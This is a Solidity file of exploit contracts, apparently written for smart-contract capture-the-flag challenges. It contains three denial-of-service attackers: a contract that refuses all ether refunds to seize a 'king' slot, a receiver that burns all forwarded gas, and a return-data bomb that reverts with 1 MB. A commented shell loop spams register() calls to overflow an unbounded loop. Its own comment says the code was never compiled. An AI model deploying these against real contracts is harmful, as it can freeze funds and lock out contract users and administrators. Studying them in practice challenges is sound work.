// SPDX-License-Identifier: MIT
// Denial of service: refuse refunds (King), burn the caller's gas (Denial), return bomb.
// NOT compiled on the machine that wrote it (no solc there): run `forge build` once before a CTF.
pragma solidity ^0.8.20;

// King: become the receiver of a `transfer`/`send`/checked `call` that must succeed for anyone else to progress.
contract RefuseEther {
    function pwn(address t) external payable {
        (bool ok,) = t.call{value: msg.value}("");
        require(ok, "claim failed");
    }
    // no receive()/fallback(): every plain ETH transfer to this contract reverts
}

// Denial: the target does partner.call{value: x}("") WITHOUT a gas limit, then continues.
contract GasBurner {
    receive() external payable {
        assembly {
            invalid()                              // consumes all forwarded gas (63/64 of the caller's)
        }
    }
}

// Target copies our return data (e.g. `(bool ok, bytes memory ret) = addr.call(...)`): make that copy unaffordable.
contract ReturnBomb {
    fallback() external payable {
        assembly {
            revert(0, 1000000)                     // 1 MB of zero bytes back to the caller
        }
    }
}

// Unbounded loop victim: push the array you can grow until the admin function cannot fit in a block.
// for i in $(seq 1 500); do cast send $TARGET 'register()' --private-key $PK; done
